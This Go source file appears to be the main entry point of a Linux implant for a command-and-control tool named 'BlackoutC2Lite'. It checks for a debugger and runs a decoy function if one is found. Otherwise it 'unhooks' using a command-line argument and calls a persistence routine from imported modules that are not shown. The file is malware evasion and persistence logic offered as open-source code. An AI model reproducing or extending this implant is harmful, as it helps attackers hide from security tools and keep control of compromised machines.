package main

import (
	"BlackoutC2Lite.linux/Modules/persistence"
	"BlackoutC2Lite.linux/Modules/Stealth/AntiSandbox"
	
	"fmt"
	"os"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.AntiDebug() {
		AntiSandbox.Calulator()
	} else {

		// for unhook
		if len(os.Args) < 2 {
			return
		}
		
		if err := AntiSandbox.Unhook(os.Args[1])
		err != nil {
			return
		}
		//unhook end 
		linux.Persistence()		

		

	
	}
}